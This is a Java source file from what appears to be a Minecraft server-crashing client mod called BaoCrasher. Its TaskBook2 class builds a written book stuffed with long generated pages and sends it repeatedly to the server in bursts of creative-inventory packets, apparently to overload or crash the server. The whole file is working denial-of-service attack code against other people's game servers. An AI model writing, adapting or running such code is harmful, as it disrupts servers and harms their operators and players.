package com.baosmp.baocrashv10.tasks;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PatternHelper;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtByte;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.CreativeInventoryActionC2SPacket;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class TaskBook2 implements NetTask {

    @Override public String name() { return "Book2"; }
    @Override public String description() { return "Creative slot book metadata [extra]"; }
    @Override public String[] argNames() { return new String[]{"packets", "chars", "pages", "sleepMs", "loops"}; }

    @Override
    public void run(String[] args) {
        int packets  = args.length > 0 ? Integer.parseInt(args[0]) : 100;
        int chars    = args.length > 1 ? Integer.parseInt(args[1]) : 500;
        int pages    = args.length > 2 ? Integer.parseInt(args[2]) : 50;
        long sleep   = args.length > 3 ? Long.parseLong(args[3])   : 1500;
        int loops    = args.length > 4 ? Integer.parseInt(args[4]) : 10;

        String pageText = PatternHelper.cap(PatternHelper.generate(Math.min(chars, 700), "BOOST1"), 1024);
        NbtCompound root = new NbtCompound();
        NbtList pageList = new NbtList();
        for (int i = 0; i < Math.min(pages, 100); i++) pageList.add(NbtString.of(pageText));
        root.putString("author", "bao");
        root.putString("title", "book");
        root.putByte("resolver", (byte) 0);
        root.put("pages", pageList);

        ItemStack book = new ItemStack(Items.WRITTEN_BOOK);
        book.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));

        AtomicInteger check = new AtomicInteger(0);
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor(r -> {
            Thread t = new Thread(r, "BaoCrasher-Book2"); t.setDaemon(true); return t;
        });
        ex.scheduleAtFixedRate(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) {
                PacketHelper.send(new CreativeInventoryActionC2SPacket(20, book));
            }
            check.incrementAndGet();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}